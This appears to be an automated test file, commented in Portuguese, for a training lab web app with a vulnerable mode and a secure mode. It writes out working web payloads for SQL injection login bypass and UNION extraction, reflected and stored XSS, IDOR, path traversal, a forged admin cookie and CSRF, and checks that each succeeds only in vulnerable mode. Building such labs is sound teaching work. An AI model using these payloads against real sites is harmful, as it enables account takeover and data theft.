// Testes automáticos: cada exploit precisa FUNCIONAR no modo vulnerável
// e FALHAR no modo seguro. Rode com: npm test
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import { criarApp } from '../server.mjs';

const servidores = {};
before(async () => {
  for (const modo of ['vuln', 'seguro']) {
    const srv = http.createServer(criarApp({ seguro: modo === 'seguro' }));
    await new Promise((r) => srv.listen(0, '127.0.0.1', r));
    servidores[modo] = { srv, base: `http://127.0.0.1:${srv.address().port}` };
  }
});
after(() => Object.values(servidores).forEach(({ srv }) => srv.close()));

const form = (o) => ({ method: 'POST', body: new URLSearchParams(o), redirect: 'manual' });
const cookieDe = (r) => (r.headers.get('set-cookie') || '').match(/sessao=([^;]+)/)?.[1];

async function login(modo, usuario, senha) {
  const r = await fetch(servidores[modo].base + '/login', form({ usuario, senha }));
  return cookieDe(r);
}
async function get(modo, caminho, cookie) {
  const r = await fetch(servidores[modo].base + caminho, {
    headers: cookie ? { Cookie: 'sessao=' + cookie } : {}, redirect: 'manual',
  });
  return { status: r.status, texto: await r.text(), headers: r.headers };
}

test('01 SQLi no login', async () => {
  const c = await login('vuln', "admin' --", 'qualquer');
  assert.ok(c, 'deveria logar como admin');
  assert.match((await get('vuln', '/admin', c)).texto, /FLAG\{sqli_login_bypass\}/);
  assert.equal(await login('seguro', "admin' --", 'qualquer'), undefined);
});

test('02 SQLi UNION na busca', async () => {
  const q = encodeURIComponent("' UNION SELECT id, nome, valor, 0 FROM segredos --");
  assert.match((await get('vuln', '/busca?q=' + q)).texto, /FLAG\{sqli_union_select\}/);
  assert.doesNotMatch((await get('seguro', '/busca?q=' + q)).texto, /FLAG\{/);
});

test('03 XSS refletido', async () => {
  const q = encodeURIComponent('<script>alert(1)</script>');
  assert.match((await get('vuln', '/busca?q=' + q)).texto, /<script>alert\(1\)<\/script>/);
  const s = await get('seguro', '/busca?q=' + q);
  assert.doesNotMatch(s.texto, /<script>alert/);
  assert.match(s.headers.get('content-security-policy'), /script-src 'self'/);
});

test('04 XSS armazenado', async () => {
  const payload = '<img src=x onerror=alert(document.cookie)>';
  const c = await login('vuln', 'aluno', 'aluno123');
  await fetch(servidores.vuln.base + '/produto/comentar', {
    ...form({ produto_id: 2, texto: payload }), headers: { Cookie: 'sessao=' + c },
  });
  assert.ok((await get('vuln', '/produto?id=2')).texto.includes(payload));
  // no modo seguro, sem token CSRF o comentário nem é aceito; e o HTML sairia escapado
  const cs = await login('seguro', 'aluno', 'aluno123');
  const r = await fetch(servidores.seguro.base + '/produto/comentar', {
    ...form({ produto_id: 2, texto: payload }), headers: { Cookie: 'sessao=' + cs },
  });
  assert.equal(r.status, 403);
  assert.ok(!(await get('seguro', '/produto?id=2')).texto.includes(payload));
});

test('03/04 cookie legível por JS (alvo do XSS)', async () => {
  const r = await get('vuln', '/');
  assert.match(r.headers.get('set-cookie'), /pista=FLAG\{xss_rouba_cookie\}/);
  const cs = await fetch(servidores.seguro.base + '/login', form({ usuario: 'aluno', senha: 'aluno123' }));
  assert.match(cs.headers.get('set-cookie'), /HttpOnly/);
});

test('05 IDOR', async () => {
  const c = await login('vuln', 'aluno', 'aluno123');
  assert.match((await get('vuln', '/pedido?id=1', c)).texto, /FLAG\{idor_pedido_alheio\}/);
  const cs = await login('seguro', 'aluno', 'aluno123');
  assert.equal((await get('seguro', '/pedido?id=1', cs)).status, 404);
  assert.equal((await get('seguro', '/pedido?id=4', cs)).status, 200);
});

test('06 Path Traversal (e a trava do laboratório)', async () => {
  assert.match((await get('vuln', '/download?arquivo=../config/segredo.txt')).texto, /FLAG\{path_traversal_ok\}/);
  assert.equal((await get('vuln', '/download?arquivo=../../../../Windows/win.ini')).status, 403);
  assert.equal((await get('seguro', '/download?arquivo=../config/segredo.txt')).status, 404);
  assert.equal((await get('seguro', '/download?arquivo=manual-do-forno.txt')).status, 200);
});

test('07 cookie forjado', async () => {
  const falso = Buffer.from(JSON.stringify({ id: 4, usuario: 'aluno', papel: 'admin' })).toString('base64');
  assert.match((await get('vuln', '/admin', falso)).texto, /FLAG\{cookie_forjado\}/);
  assert.notEqual((await get('seguro', '/admin', falso)).status, 200);
  const real = await login('seguro', 'aluno', 'aluno123');
  const [dados, assinatura] = real.split('.');
  const adulterado = Buffer.from(JSON.stringify({ id: 1, usuario: 'admin', papel: 'admin' })).toString('base64');
  assert.ok(dados && assinatura);
  assert.notEqual((await get('seguro', '/admin', adulterado + '.' + assinatura)).status, 200);
});

test('08 robots.txt expõe backup', async () => {
  assert.match((await get('vuln', '/robots.txt')).texto, /backup-antigo/);
  assert.match((await get('vuln', '/backup-antigo/credenciais.txt')).texto, /FLAG\{robots_revela_demais\}/);
  assert.equal((await get('seguro', '/backup-antigo/credenciais.txt')).status, 404);
});

test('09 CSRF', async () => {
  const c = await login('vuln', 'aluno', 'aluno123');
  await fetch(servidores.vuln.base + '/perfil/email', {
    ...form({ email: 'hacker@malvado.lab' }),
    headers: { Cookie: 'sessao=' + c, Origin: 'http://127.0.0.1:4000' },
  });
  const perfil = (await get('vuln', '/perfil', c)).texto;
  assert.match(perfil, /hacker@malvado\.lab/);
  assert.match(perfil, /FLAG\{csrf_sem_token\}/);
  const cs = await login('seguro', 'aluno', 'aluno123');
  const r = await fetch(servidores.seguro.base + '/perfil/email', {
    ...form({ email: 'hacker@malvado.lab' }),
    headers: { Cookie: 'sessao=' + cs, Origin: 'http://127.0.0.1:4000' },
  });
  assert.equal(r.status, 403);
});

test('placar reconhece flags', async () => {
  const r = await fetch(servidores.vuln.base + '/placar/verificar', form({ flag: 'FLAG{idor_pedido_alheio}' }));
  assert.match((await r.json()).desafio, /IDOR/);
});
